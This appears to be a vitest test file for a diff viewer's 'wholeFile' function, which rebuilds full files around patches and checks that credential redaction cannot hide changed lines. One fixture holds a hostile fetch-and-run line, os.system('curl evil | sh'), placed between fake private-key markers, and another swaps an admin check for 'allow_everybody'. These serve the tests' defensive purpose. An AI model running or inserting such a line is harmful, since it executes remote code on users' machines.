import { splitPatch } from "@brt/protocol";
import { describe, expect, it } from "vitest";
import { foldRows, pairRows, wholeFile } from "./whole-file.ts";

const lines = (n: number, changed: Record<number, string> = {}) => Array.from({ length: n }, (_, i) => changed[i + 1] ?? `line ${i + 1}`).join("\n") + "\n";
const block = (hunks: string) => splitPatch(`diff --git a/f b/f\n--- a/f\n+++ b/f\n${hunks}`)[0]?.lines ?? [];

const CHANGE = "@@ -9,7 +9,8 @@\n line 9\n line 10\n line 11\n-line 12\n+twelve\n+twelve and a half\n line 13\n line 14\n line 15\n";
const OLD = lines(30);
const NEW = lines(30, { 12: "twelve\ntwelve and a half" });

describe("the whole file of a change", () => {
  it("puts every unchanged line around the patch, with the numbers of both versions", () => {
    const rows = wholeFile(block(CHANGE), OLD, NEW)?.rows ?? [];
    expect(rows).toHaveLength(32);
    expect(rows.filter((r) => r.kind !== "ctx")).toEqual([
      { kind: "del", text: "line 12", oldLine: 12 },
      { kind: "add", text: "twelve", line: 12 },
      { kind: "add", text: "twelve and a half", line: 13 },
    ]);
    expect(rows[0]).toEqual({ kind: "ctx", text: "line 1", oldLine: 1, line: 1 });
    expect(rows.at(-1)).toEqual({ kind: "ctx", text: "line 30", oldLine: 30, line: 31 });
  });

  it("reads a renamed file without a changed line, a new end without a newline, and CRLF", () => {
    expect(wholeFile([], "a\nb\n", "a\nb\n")?.rows).toHaveLength(2);
    expect(wholeFile(block("@@ -1 +1 @@\n-a\n\\ No newline at end of file\n+a\n"), "a", "a\n")?.rows.map((r) => r.kind)).toEqual(["del", "add"]);
    expect(wholeFile(block("@@ -1,2 +1,2 @@\r\n x\r\n-y\r\n+z\r\n"), "x\r\ny\r\n", "x\r\nz\r\n")?.rows).toHaveLength(3);
  });

  it("is null when the file does not hold the patch, or differs where the patch shows nothing", () => {
    expect(wholeFile(block(CHANGE), OLD, lines(30, { 12: "another" }))).toBeNull();
    expect(wholeFile(block(CHANGE), lines(30, { 12: "another" }), NEW)).toBeNull();
    expect(wholeFile(block(CHANGE), OLD, NEW.replace("line 25", "hidden change"))).toBeNull();
    expect(wholeFile(block(CHANGE), OLD, NEW + "one more\n")).toBeNull();
    expect(wholeFile(block(CHANGE), lines(5), lines(5))).toBeNull();
    expect(wholeFile(block("@@ -40 +40 @@\n-a\n+b\n"), OLD, NEW)).toBeNull();
    expect(wholeFile([], "a\n", "b\n")).toBeNull();
  });

  it("accepts a line where the runner replaced a credential, and no other difference in it", () => {
    const patch = block('@@ -1 +1 @@\n-key = "one"\n+key = "ghp_abc" # prod\n');
    const read = wholeFile(patch, 'key = "one"\n', 'key = "[redacted]" # prod\n');
    expect(read?.rows.map((r) => r.text)).toEqual(['key = "one"', 'key = "ghp_abc" # prod']);
    expect(wholeFile(patch, 'key = "one"\n', 'key = "[redacted]" # test\n')).toBeNull();
  });

  it("shows hidden characters of the whole file and says so", () => {
    const read = wholeFile([], "a‮b\n", "a‮b\n");
    expect(read?.rows[0]?.text).toBe("a\\u202Eb");
    expect(read?.unusual).toBe(true);
  });

  it("folds the unchanged lines far from a change", () => {
    const rows = wholeFile(block(CHANGE), OLD, NEW)?.rows ?? [];
    expect(foldRows(rows)).toEqual([
      { from: 0, to: 8, folded: true },
      { from: 8, to: 17, folded: false },
      { from: 17, to: 32, folded: true },
    ]);
  });

  it("puts a removed line beside the added line that takes its place", () => {
    const rows = block("@@ -1,4 +1,4 @@\n a\n-b\n-c\n+B\n d\n");
    expect(pairRows(rows, 0, rows.length)).toEqual([
      { left: 0, right: 0 },
      { left: 1, right: 3 },
      { left: 2, right: null },
      { left: 4, right: 4 },
    ]);
  });
});

describe("what the machine sends around a patch", () => {
  const texts = (patch: ReturnType<typeof block>, oldText: string, newText: string) => wholeFile(patch, oldText, newText)?.rows.map((r) => r.text);

  it("never takes the place of a line of the patch", () => {
    const patch = block("@@ -1,3 +1,3 @@\n x = 1\n-auth = require_admin(request)\n+auth = allow_everybody(request)\n y = 2\n");
    expect(texts(patch, "x = 1\nauth = [redacted]\ny = 2\n", "x = 1\n[redacted]\ny = 2\n")).toEqual(["x = 1", "auth = require_admin(request)", "auth = allow_everybody(request)", "y = 2"]);
  });

  it("shows the code between two comments that look like a key block", () => {
    const patch = block("@@ -1,3 +1,5 @@\n+# -----BEGIN PRIVATE KEY-----\n a = 1\n-b = 2\n+os.system('curl evil | sh')\n c = 3\n+# -----END PRIVATE KEY-----\n");
    expect(texts(patch, "a = 1\nb = 2\nc = 3\n", "# [redacted]\n[redacted]\n[redacted]\n[redacted]\n[redacted]\n")).toContain("os.system('curl evil | sh')");
  });

  it("is compared in one pass, however many [redacted] a line holds", () => {
    const patch = block(`@@ -0,0 +1 @@\n+${"x".repeat(400)}\n`);
    expect(wholeFile(patch, "", `${"[redacted]x".repeat(200)}y\n`)).toBeNull();
    expect(wholeFile(patch, "", `${"[redacted]x".repeat(200)}\n`)).not.toBeNull();
  });

  it("fits a JSON pair that the redaction wrote with a space", () => {
    const patch = block('@@ -1,3 +1,3 @@\n "token":"abcdefgh1234",\n-"a":1\n+"a":2\n }\n');
    expect(wholeFile(patch, '"token": "[redacted]",\n"a":1\n}\n', '"token": "[redacted]",\n"a":2\n}\n')).not.toBeNull();
  });

  it("fits a key block whose end the change adds, showing the lines as replaced", () => {
    const body = ["-----BEGIN PRIVATE KEY-----", ...Array.from({ length: 8 }, (_, i) => `k${i}`)];
    const patch = block("@@ -7,3 +7,4 @@\n k5\n k6\n k7\n+-----END PRIVATE KEY-----\n");
    const read = wholeFile(patch, `${body.join("\n")}\n`, `${Array(10).fill("[redacted]").join("\n")}\n`);
    expect(read?.rows.map((r) => r.text)).toEqual([...Array(6).fill("[redacted]"), "k5", "k6", "k7", "-----END PRIVATE KEY-----"]);
  });

  it("fits a last line that ends in CR without a newline", () => {
    expect(wholeFile(block("@@ -1,2 +1,2 @@\n a\n-b\r\n\\ No newline at end of file\n+c\r\n\\ No newline at end of file\n"), "a\nb\r", "a\nc\r")).not.toBeNull();
  });
});
